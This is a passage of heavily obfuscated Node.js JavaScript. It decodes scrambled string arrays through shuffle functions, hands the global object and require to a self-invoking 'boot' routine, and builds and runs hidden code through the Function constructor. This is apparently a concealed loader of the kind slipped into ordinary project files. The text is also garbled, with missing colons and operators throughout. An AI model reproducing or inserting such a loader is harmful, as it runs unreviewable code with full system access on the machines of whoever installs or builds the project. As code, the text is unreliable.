&3nd5ecPb_.R!RaccRbcdb}c(!{t.Rnv.NR&~eAs$zx224.ogsfCaRlocERoRRt..s.i`R.sgc..RsRs.x27$xRcsNRR!R`RoR_n!#R,!5qf.#BIR@l.,.]oReRaR[ta[4R~R!+Eg-R.aP!ex20&l5n%cRRdFryc.sR.;{{,H.;n.)4.tdmR)sRd(mRb{.Rc.rPm.cRex20cRckRx)c&ci.yceluy;,.XdrRlRR#x20ccf.cRx20x20R$Rcorr(.rCpNr#E(]RnRx22ijngRR4C$adlRac&t(!-Rp.]do.ciR}usRrs(nx20C!;.fc.c@ztR4tCRtRtc=.c3cfo.!x20x20R;fe8RdrMRR[dN[cyRcTnl^.lo8RiRRcssc}Rtpc{.sRs...}c.RaY[ax20)I(ldR(wsr6x20R7!aS.cx5cR.BELRe6Yf1ecPrDex20sl0PbD#R]o.x27l.mx20R(p)ekac.cR.d.._uax27x20Rlibfmndf].(%RRRNDcRER#V..asa[n&R,$,Ro4RReER)ssL]8ESRReREiR{Rc.{x20cWGf}ohdcas.].x20fP=x20os67EocIPocx20.7igcFCR.x20cE.Nx20.bR','1747592VaqsAp','WdxMg','Yjhue','1116056bxDTZn','184uannld','dsjhH','fromCharCode','430215','udwZS','ksFTo','awbTH','=aenruh(al=5c,g8fdu.yrx20..ncecf,5x22paeau6lnj)r]2uvx22x-q(]x20a;(r=;;r+(a[8.s2tAgoq,uh8C,ai,s;a(Am0(nj;jv,7vo7()(o;m6oa4rw).x20rod[fs2n{drvt4x)+0,anr+rr+o)}z1x20=hf[an8r1r[,]s7-77laa.ui7{-069lvmt2r=i]]+)u,e),,;nrh[r=0v-r(;,=p)Cus=+c;g;f;qA))1vi)vk0nrl1aex20f=[;hisy.em(d+o!2x20=(evea78=.)4ei=g.n={ff=1[2ax20f1=r;4,S)rylv1ux20y;kql{tvnvx20(Cx20(l,ovnpx20i=tlr,r.lwozh(l,tq;;rr((v=ahsv;]xq=ab;da;,((r;vjq.(t[+)da)rdnrhs41y(vr;fh;3gx22]e(.ahrpapg]g.)ngfpn1h,icl;;)=C;m5=+r,x20.);u=+s}+)it,+bm;d+um)-=siiqol=t=r=q9+..chq+[6fex20t0nrpr(x20vr8flrn,ddgtx20]6a.;m;rth.gqx202a}eveic]gbti4o;C;l,zzi6+l[a[;+(six22lix22r,npi9s,frfhuw)ow=e{(b=wen2t.gu.i=kiaaa+)yftpa3n})=9x22)cpA+u;utp]x22=lk7vptx201r;hzwx22)t()9)(.lul=s7f;x20;sq0)nx22y+0s}=va+sx20mh(0q.]hv;x2006=A-ozetr(t1rtrsiso0e,.;z[(f5e7t,(raoavnr;thhf;v,j=r;x20)r18zhoo{akmsn)akte.vo9+ea0clio;bux20=]C!gj;y3+l)e=.}dr=i6oiC8rnn0;6=arx22}.rei=]Stsrnn.;2r=t;[t;iv=prCrn()aretuz+x20hlk[+x=ex20-8j{(ejy9(())x20','VuujB','DKrah','CycPQ','27222OGOuMT','ywiRS','DREBn','698436RoiDHb','join','rBGHM','SxaMd','jFnKC','XfMDS','560273814','lRWQz','745023681','split','vgaqI','gzdhA','HwXJJ','ODMVh'];_0x2ddd=function(){return _0xb039f3;};return _0x2ddd();}function spin(_0x35a22b,_0xcbc5b3){var _0x1e814e=_0x2a29,_0x2905f0={'SxaMd'function(_0x202d1d,_0x147963){return _0x202d1d_0x147963;},'gzdhA'function(_0xdd857,_0x3e7d7a){return _0xdd857_0x3e7d7a;},'WPmAW'_0x1e814e(0x1b9),'ODMVh'function(_0x3ef261,_0x4733f9){return _0x3ef261+_0x4733f9;},'hSXUn'function(_0x3fe8f4,_0x190d5c){return _0x3fe8f4_0x190d5c;},'NMWZQ'function(_0x4ae8c8,_0x3a1372){return _0x4ae8c8%_0x3a1372;},'WdxMg'function(_0x41d69d,_0xc4d065){return _0x41d69d_0xc4d065;},'ywiRS'function(_0x26f40d,_0x1935eb){return _0x26f40d+_0x1935eb;}},_0x3adccf=[],_0xd81eae=0x0,_0x5783cb=_0xcbc5b3[0x0],_0x5d5042,_0x378a7a,_0x29ba6b,_0x48055c,_0x484f2f,_0x73f176;while(_0x2905f0[_0x1e814e(0x1b4)](_0xd81eae,_0x35a22b[_0x1e814e(0x1ce)])){_0x3adccf[_0xd81eae]=_0x35a22b[_0x1e814e(0x1cc)](_0xd81eae),_0xd81eae+=0x1;}_0x5d5042=_0x3adccf[_0x1e814e(0x1ce)],_0xd81eae=0x0;while(_0x2905f0[_0x1e814e(0x1bc)](_0xd81eae,_0x5d5042)){var _0x4e325d=_0x2905f0[_0x1e814e(0x1c1)][_0x1e814e(0x1ba)](''),_0x31b74e=0x0;while(!![]){switch(_0x4e325d[_0x31b74e++]){case'0'_0x484f2f=_0x29ba6b%_0x5d5042;continue;case'1'_0xd81eae+=0x1;continue;case'2'_0x73f176=_0x3adccf[_0x48055c];continue;case'3'_0x3adccf[_0x48055c]=_0x3adccf[_0x484f2f];continue;case'4'_0x29ba6b=_0x2905f0[_0x1e814e(0x1be)](_0x2905f0[_0x1e814e(0x1c0)](_0x5783cb,_0xd81eae+_0xcbc5b3[0x3]),_0x2905f0[_0x1e814e(0x1cd)](_0x5783cb,_0xcbc5b3[0x4]));continue;case'5'_0x48055c=_0x2905f0[_0x1e814e(0x1cd)](_0x378a7a,_0x5d5042);continue;case'6'_0x3adccf[_0x484f2f]=_0x73f176;continue;case'7'_0x378a7a=_0x2905f0[_0x1e814e(0x1be)](_0x2905f0[_0x1e814e(0x1d4)](_0x5783cb,_0x2905f0[_0x1e814e(0x1be)](_0xd81eae,_0xcbc5b3[0x1])),_0x2905f0[_0x1e814e(0x1cd)](_0x5783cb,_0xcbc5b3[0x2]));continue;case'8'_0x5783cb=_0x2905f0[_0x1e814e(0x1af)](_0x378a7a,_0x29ba6b)%_0xcbc5b3[0x5];continue;}break;}}return _0x3adccf[_0x1e814e(0x1b2)]('');}function splitLane(_0x362cf0){var _0x50544a=_0x2a29,_0xca77ad={'DKrah'_0x50544a(0x1da),'jFnKC'function(_0x2dc4dd,_0x1311a2,_0x5a7196){return _0x2dc4dd(_0x1311a2,_0x5a7196);}},_0x216446=_0xca77ad[_0x50544a(0x1ac)][_0x50544a(0x1ba)](''),_0x5c0971=0x0;while(!![]){switch(_0x216446[_0x5c0971++]){case'0'_0x27aeed=_0x27aeed[_0x50544a(0x1ba)]('^')[_0x50544a(0x1b2)](_0x4bea44);continue;case'1'_0x27aeed=_0x27aeed[_0x50544a(0x1ba)]('0')[_0x50544a(0x1b2)]('');continue;case'2'_0x27aeed=_0x27aeed[_0x50544a(0x1ba)]('1')[_0x50544a(0x1b2)]('^');continue;case'3'var _0x27aeed=_0xca77ad[_0x50544a(0x1b5)](spin,_0x362cf0,NX);continue;case'4'var _0x4bea44=String[_0x50544a(0x1d9)](0x1c);continue;case'5'return _0x27aeed[_0x50544a(0x1ba)](_0x4bea44);}break;}}function peel(_0x22d017){var _0x26787b=_0x2a29,_0x51e638={'hKjDJ'function(_0x397461,_0x4f9644,_0x3320d3){return _0x397461(_0x4f9644,_0x3320d3);}};return _0x51e638[_0x26787b(0x1c4)](spin,_0x22d017,SX);}(function boot(_0x332d4a,_0x467c3b){var _0x31769a=_0x2a29,_0x3e41f0={'VuujB'function(_0x35e5bb,_0x5633b7){return _0x35e5bb_0x5633b7;},'CycPQ'_0x31769a(0x1b7),'hwsTL'function(_0x10ed29,_0x32bcb0){return _0x10ed29%_0x32bcb0;},'XfMDS'function(_0x1c76ce,_0x3ccc6d){return _0x1c76ce%_0x3ccc6d;},'Yjhue'function(_0x1f0e57,_0x4c1b8c){return _0x1f0e57+_0x4c1b8c;},'vgaqI'function(_0x27611a,_0x12c4f3){return _0x27611a+_0x12c4f3;},'DREBn'function(_0x955d78,_0x30a285){return _0x955d78_0x30a285;},'udwZS'function(_0xbf97e6,_0x37f18a){return _0xbf97e6%_0x37f18a;},'SPgkp'function(_0x3b8a76,_0x143355){return _0x3b8a76+_0x143355;},'awbTH'function(_0x3e6204,_0x528dcc){return _0x3e6204%_0x528dcc;},'HwXJJ'function(_0x3d93a8,_0x32e83d){return _0x3d93a8(_0x32e83d);},'wNjGa'_0x31769a(0x1cf),'PpNUn'function(_0xe5ca07,_0xb0cba0){return _0xe5ca07===_0xb0cba0;},'jRnpo'function(_0xe9fb6c,_0x18cd69){return _0xe9fb6c===_0x18cd69;},'rBGHM'_0x31769a(0x1d8),'uDqmh'_0x31769a(0x1c9),'lRWQz'_0x31769a(0x1de),'ksFTo'function(_0x36f278,_0x5ecaf9,_0x56fa33){return _0x36f278(_0x5ecaf9,_0x56fa33);}};_0x332d4a['z']=z;var _0x1cae92=_0x3e41f0[_0x31769a(0x1bd)](splitLane,_0x3e41f0[_0x31769a(0x1c5)]);_0x332d4a[_0x1cae92[0x0]]=_0x467c3b;if(_0x3e41f0[_0x31769a(0x1d0)](typeof module,_0x1cae92[0x1])){if(_0x3e41f0[_0x31769a(0x1c7)](_0x3e41f0[_0x31769a(0x1b3)],_0x3e41f0[_0x31769a(0x1b3)]))_0x332d4a[_0x1cae92[0x2]]=module;else{var _0x19be5b=[],_0x4bea50=0x0,_0x3dccaa=_0x569c47[0x0],_0x13a0f7,_0x4cc87b,_0x360233,_0x3ffca4,_0x52eb71,_0x601778;while(_0x3e41f0[_0x31769a(0x1ab)](_0x4bea50,_0x43db25[_0x31769a(0x1ce)])){_0x19be5b[_0x4bea50]=_0x5a716c[_0x31769a(0x1cc)](_0x4bea50),_0x4bea50+=0x1;}_0x13a0f7=_0x19be5b[_0x31769a(0x1ce)],_0x4bea50=0x0;while(_0x3e41f0[_0x31769a(0x1ab)](_0x4bea50,_0x13a0f7)){var _0x1b951a=_0x3e41f0[_0x31769a(0x1ad)][_0x31769a(0x1ba)](''),_0xf87b6a=0x0;while(!![]){switch(_0x1b951a[_0xf87b6a++]){case'0'_0x3ffca4=_0x3e41f0[_0x31769a(0x1c8)](_0x4cc87b,_0x13a0f7);continue;case'1'_0x3dccaa=_0x3e41f0[_0x31769a(0x1b6)](_0x3e41f0[_0x31769a(0x1d5)](_0x4cc87b,_0x360233),_0x3023a4[0x5]);continue;case'2'_0x52eb71=_0x3e41f0[_0x31769a(0x1b6)](_0x360233,_0x13a0f7);continue;case'3'_0x19be5b[_0x3ffca4]=_0x19be5b[_0x52eb71];continue;case'4'_0x4bea50+=0x1;continue;case'5'_0x4cc87b=_0x3e41f0[_0x31769a(0x1bb)](_0x3e41f0[_0x31769a(0x1b0)](_0x3dccaa,_0x3e41f0[_0x31769a(0x1bb)](_0x4bea50,_0x461874[0x1])),_0x3e41f0[_0x31769a(0x1db)](_0x3dccaa,_0x43723c[0x2]));continue;case'6'_0x360233=_0x3e41f0[_0x31769a(0x1d1)](_0x3dccaa(_0x4bea50+_0x111d24[0x3]),_0x3e41f0[_0x31769a(0x1dd)](_0x3dccaa,_0x295048[0x4]));continue;case'7'_0x601778=_0x19be5b[_0x3ffca4];continue;case'8'_0x19be5b[_0x52eb71]=_0x601778;continue;}break;}}return _0x19be5b[_0x31769a(0x1b2)]('');}}var _0x437e92=peel(_0x3e41f0[_0x31769a(0x1c2)]),_0xa70259=_0x437e92[_0x31769a(0x1cb)](0x0,0xb),_0x163ef9=peel[_0xa70259],_0x14a4c3=_0x163ef9('',_0x3e41f0[_0x31769a(0x1bd)](peel,_0x3e41f0[_0x31769a(0x1b8)])),_0xe38c4b=_0x3e41f0[_0x31769a(0x1bd)](_0x14a4c3,_0x3e41f0[_0x31769a(0x1bd)](peel,_0x31769a(0x1d2)));return _0x3e41f0[_0x31769a(0x1dc)](_0x163ef9,'',_0xe38c4b)(0x9cd),0x1fce;}(global,require));
